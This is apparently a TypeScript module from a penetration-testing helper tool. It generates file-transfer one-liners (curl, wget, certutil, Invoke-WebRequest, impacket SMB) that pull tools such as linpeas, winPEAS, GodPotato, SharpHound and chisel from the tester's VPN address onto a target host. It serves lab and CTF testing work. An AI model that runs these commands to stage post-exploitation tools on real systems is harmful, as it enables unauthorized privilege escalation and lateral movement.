import { hostOrIp } from "./scope-target.ts";

export type TransferOs = "linux" | "windows";
export type TransferClient = "curl" | "wget" | "certutil" | "iwr" | "curl-win";

const CLIENTS: Record<TransferOs, TransferClient[]> = {
  linux: ["curl", "wget"],
  windows: ["certutil", "iwr", "curl-win"],
};

function hostOk(value: string): boolean {
  const host = hostOrIp(value);
  if (!host) return false;
  if (host === "127.0.0.1" || host === "localhost" || host === "0.0.0.0" || host.startsWith("127.")) return false;
  return true;
}

function safeRel(file: string): { rel: string; base: string } | null {
  const parts = file.trim().split("/").filter((part) => part.length > 0);
  if (parts.length === 0 || parts.length > 4) return null;
  if (parts.some((part) => part === "." || part === ".." || !/^[A-Za-z0-9][A-Za-z0-9._-]{0,80}$/.test(part))) return null;
  const base = parts[parts.length - 1];
  if (!base) return null;
  return { rel: parts.join("/"), base };
}

/** POSIX single quotes. A quote inside the value is closed, escaped, and reopened. */
export function posixShellQuote(value: string): string {
  return `'${value.replaceAll("'", `'\\''`)}'`;
}

/** cmd.exe double quotes. An interior quote is doubled. */
export function windowsCmdQuote(value: string): string {
  return `"${value.replaceAll('"', '""')}"`;
}

function downloadBaseName(filename: string): string {
  const parts = filename.replaceAll("\\", "/").split("/").filter((part) => part.length > 0);
  return parts[parts.length - 1] ?? filename;
}

function encodePublicPath(publicPath: string): string | null {
  const parts = publicPath.trim().split("/").filter((part) => part.length > 0);
  if (parts.length === 0) return null;
  if (parts.some((part) => part === "." || part === ".." || part.includes("\0"))) return null;
  return parts.map((part) => encodeURIComponent(part)).join("/");
}

/** Live file URL from the page origin the viewer opened, including LAN IP or localhost. */
export function originFileUrl(origin: string, href: string): string | null {
  const base = origin.trim();
  if (!/^https?:\/\/[^/\s]+$/i.test(base)) return null;
  let path = href.trim();
  if (!path) return null;
  if (!path.startsWith("/")) path = `/${path}`;
  if (path.includes("\\") || path.includes("\0") || path.includes("://")) return null;
  try {
    const url = new URL(path, `${base}/`);
    if (url.origin !== new URL(base).origin) return null;
    return url.href;
  } catch {
    return null;
  }
}

/** Desk transfer URL. The host is the address the target can reach. */
export function deskFileUrl(host: string, port: string, publicPath: string): string | null {
  const named = hostOrIp(host.trim());
  if (!named) return null;
  if (named === "127.0.0.1" || named === "localhost" || named === "0.0.0.0" || named.startsWith("127.")) return null;
  if (!/^\d{1,5}$/.test(port.trim())) return null;
  const n = Number(port);
  if (n < 1 || n > 65535) return null;
  const encoded = encodePublicPath(publicPath);
  if (!encoded) return null;
  return `http://${named}:${String(n)}/${encoded}`;
}

/** Linux curl save into /tmp, matching the desk transfer commands. */
export function linuxFileDownloadCommand(url: string, filename: string): string {
  const dest = `/tmp/${downloadBaseName(filename)}`;
  return `curl -o ${posixShellQuote(dest)} ${posixShellQuote(url)}`;
}

/** Windows certutil save into Public, matching the desk transfer commands. */
export function windowsFileDownloadCommand(url: string, filename: string): string {
  const dest = `C:\\Users\\Public\\${downloadBaseName(filename)}`;
  return `certutil -urlcache -split -f ${windowsCmdQuote(url)} ${windowsCmdQuote(dest)}`;
}

export function fileDownloadCommands(url: string, filename: string): { linux: string; windows: string } {
  return {
    linux: linuxFileDownloadCommand(url, filename),
    windows: windowsFileDownloadCommand(url, filename),
  };
}

/**
 * Inline copy handler for the port-80 file host.
 * The URL is built from the page origin so a VPN or LAN address stays exact.
 * No absolute URL is written into the HTML.
 */
export const FILE_HOST_COPY_SCRIPT = `(function () {
  function posixQuote(value) {
    return "'" + String(value).split("'").join("'\\\\''") + "'";
  }
  function cmdQuote(value) {
    return '"' + String(value).split('"').join('""') + '"';
  }
  function baseName(name) {
    var parts = String(name).replace(/\\\\/g, "/").split("/");
    var last = "";
    for (var i = 0; i < parts.length; i++) {
      if (parts[i]) last = parts[i];
    }
    return last || String(name);
  }
  function fileUrl(href) {
    var origin = window.location.origin;
    if (!origin) origin = window.location.protocol + "//" + window.location.host;
    var path = String(href || "");
    if (path.charAt(0) !== "/") path = "/" + path;
    return origin + path;
  }
  function linuxCommand(url, name) {
    return "curl -o " + posixQuote("/tmp/" + baseName(name)) + " " + posixQuote(url);
  }
  function windowsCommand(url, name) {
    return "certutil -urlcache -split -f " + cmdQuote(url) + " " + cmdQuote("C:\\\\Users\\\\Public\\\\" + baseName(name));
  }
  function copyText(text) {
    function fallback() {
      var area = document.createElement("textarea");
      area.value = text;
      area.setAttribute("readonly", "");
      area.style.position = "fixed";
      area.style.top = "0";
      area.style.left = "-9999px";
      document.body.appendChild(area);
      area.focus();
      area.select();
      var ok = false;
      try { ok = document.execCommand("copy"); } catch (err) { ok = false; }
      document.body.removeChild(area);
      return ok;
    }
    if (navigator.clipboard && navigator.clipboard.writeText) {
      return navigator.clipboard.writeText(text).then(function () { return true; }).catch(function () { return fallback(); });
    }
    return Promise.resolve(fallback());
  }
  function commandFor(button) {
    var href = button.getAttribute("data-href") || "";
    var name = button.getAttribute("data-name") || "";
    var os = button.getAttribute("data-os") || "";
    var url = fileUrl(href);
    return os === "windows" ? windowsCommand(url, name) : linuxCommand(url, name);
  }
  function paintTitles() {
    var buttons = document.querySelectorAll("button.copy-cmd");
    for (var i = 0; i < buttons.length; i++) {
      buttons[i].setAttribute("title", commandFor(buttons[i]));
    }
  }
  paintTitles();
  document.addEventListener("click", function (event) {
    var node = event.target;
    var button = node && node.closest ? node.closest("button.copy-cmd") : null;
    if (!button) return;
    var command = commandFor(button);
    var label = button.getAttribute("data-label") || "Copy";
    copyText(command).then(function (ok) {
      if (!ok) return;
      button.textContent = "Copied";
      window.setTimeout(function () { button.textContent = label; }, 1200);
    });
  });
})();`;

export function transferPlan(input: {
  host: string;
  port: string;
  file: string;
  os: TransferOs;
  client: TransferClient;
}): { command: string; url: string; why: string } | { error: string } {
  const host = input.host.trim();
  const file = input.file.trim();
  if (!host) return { error: "The address is your tun0 address. 127.0.0.1 is this desk, and the target cannot reach it." };
  if (host === "127.0.0.1" || host === "localhost" || host === "0.0.0.0" || host.startsWith("127.")) {
    return { error: "That address is this desk. The target cannot reach it. Use the tun0 address from ip a." };
  }
  if (!hostOk(host)) return { error: "The address is one IP or one host name." };
  if (!/^\d{1,5}$/.test(input.port) || Number(input.port) < 1 || Number(input.port) > 65535) {
    return { error: "The port is the one serving the uploads folder, usually 80." };
  }
  const port = String(Number(input.port));
  const named = safeRel(file);
  if (!named) return { error: "Pick a file in the uploads folder. The name is letters, numbers, dots, and hyphens. No .." };
  if (!CLIENTS[input.os].includes(input.client)) return { error: "That client does not belong to this operating system." };
  const path = named.rel
    .split("/")
    .map((part) => encodeURIComponent(part))
    .join("/");
  const url = `http://${host}:${port}/${path}`;
  const command =
    input.client === "curl"
      ? `curl -o /tmp/${named.base} ${url}`
      : input.client === "wget"
        ? `wget ${url} -O /tmp/${named.base}`
        : input.client === "certutil"
          ? `certutil -urlcache -split -f ${url} C:\\Users\\Public\\${named.base}`
          : input.client === "curl-win"
            ? `curl.exe -o C:\\Users\\Public\\${named.base} ${url}`
            : `powershell -c "Invoke-WebRequest ${url} -OutFile C:\\Users\\Public\\${named.base}"`;
  return {
    command,
    url,
    why:
      input.os === "windows"
        ? "Paste this on the Windows host. certutil -urlcache -split -f fetches the URL into that path. IWR is Invoke-WebRequest, and -OutFile is the same save. curl.exe -o is the curl that ships with Windows 10 and later, and -o is the save path. Use curl.exe, not curl, because curl is an alias for Invoke-WebRequest in Windows PowerShell. Then dir the file and compare the size with Kali. A few hundred bytes is an HTML page, not the tool."
        : "Paste this on the Linux host. curl -o and wget -O both write the response to /tmp. Then ls -l on both sides. The sizes match, or the file is an error page. chmod +x only if you are about to run a binary.",
  };
}

const WINDOWS_EXT = new Set(["exe", "ps1", "dll", "bat"]);
const LINUX_EXT = new Set(["sh", "py", "elf"]);

/** An empty name is left alone. Linux for a script, an ELF, or no extension. Windows for exe, ps1, dll, and bat. Unknown extensions are left alone. */
export function transferOsForFile(file: string): TransferOs | null {
  const base = file.trim().split("/").filter((part) => part.length > 0).pop() ?? "";
  if (!base) return null;
  const dot = base.lastIndexOf(".");
  const ext = dot <= 0 ? "" : base.slice(dot + 1).toLowerCase();
  if (ext === "" || LINUX_EXT.has(ext)) return "linux";
  if (WINDOWS_EXT.has(ext)) return "windows";
  return null;
}

export type FileHostNotice = { port: number; listening: boolean };

/** The desk serves one uploads port. Another port is a separate python server. A low port warns only when this host is not listening. */
export function transferPortWarning(port: string, host: FileHostNotice = { port: 80, listening: false }): string | null {
  const text = port.trim();
  if (!/^\d{1,5}$/.test(text)) return null;
  const n = Number(text);
  if (n < 1 || n > 65535) return null;
  if (n !== host.port) {
    return `This desk serves the uploads folder on port ${host.port} only. For port ${n}, run \`python3 -m http.server ${n}\` in the uploads folder.`;
  }
  if (n < 1024 && !host.listening) {
    return "A port below 1024 only works if this desk is running as root. Otherwise the file host cannot bind it, and the target will not get the file.";
  }
  return null;
}

export const TRANSFER_PRESETS = [
  { id: "linpeas", file: "linpeas.sh" },
  { id: "winpeas", file: "winPEASx64.exe" },
  { id: "accesschk", file: "accesschk.exe" },
  { id: "pspy", file: "pspy64" },
  { id: "godpotato", file: "GodPotato-NET4.exe" },
  { id: "sharphound", file: "SharpHound.exe" },
  { id: "chisel", file: "chisel_agent" },
  { id: "chisel-win", file: "chisel_agent.exe" },
] as const;

function plainAbsoluteDir(dir: string): string | null {
  const trimmed = dir.trim().replace(/\/+$/, "");
  if (!trimmed.startsWith("/") || trimmed.length > 240) return null;
  if (!/^\/[A-Za-z0-9._/-]+$/.test(trimmed)) return null;
  if (trimmed.split("/").some((part) => part === "." || part === "..")) return null;
  return trimmed;
}

/** Every one-liner for the same file. The address is tun0. Nothing is started from here. */
export function transferBundle(input: {
  host: string;
  port: string;
  file: string;
  smb?: { dir: string; rel: string };
}): { lines: { label: string; command: string }[] } | { error: string } {
  const labels: { label: string; os: TransferOs; client: TransferClient }[] = [
    { label: "curl", os: "linux", client: "curl" },
    { label: "wget", os: "linux", client: "wget" },
    { label: "certutil", os: "windows", client: "certutil" },
    { label: "iwr", os: "windows", client: "iwr" },
    { label: "curl.exe", os: "windows", client: "curl-win" },
  ];
  const lines: { label: string; command: string }[] = [];
  for (const item of labels) {
    const plan = transferPlan({ ...input, os: item.os, client: item.client });
    if ("error" in plan) return plan;
    lines.push({ label: item.label, command: plan.command });
  }
  const host = input.host.trim();
  const named = safeRel(input.file);
  if (!named) return { error: "Pick a file in the uploads folder." };
  if (input.smb) {
    const share = safeRel(input.smb.rel);
    const dir = plainAbsoluteDir(input.smb.dir);
    if (!share || !dir) {
      lines.push({
        label: "smb",
        command: "The custom folder needs a plain absolute path before this page will build an smbserver command.",
      });
    } else {
      const winPath = share.rel.replaceAll("/", "\\");
      lines.push({
        label: "smb",
        command: `cd ${dir} && impacket-smbserver desk . -smb2support\ncopy \\\\${host}\\desk\\${winPath} C:\\Users\\Public\\${share.base}`,
      });
    }
    return { lines };
  }
  const winPath = named.rel.replaceAll("/", "\\");
  lines.push({
    label: "smb",
    command: `cd uploads && impacket-smbserver desk . -smb2support\ncopy \\\\${host}\\desk\\${winPath} C:\\Users\\Public\\${named.base}`,
  });
  return { lines };
}
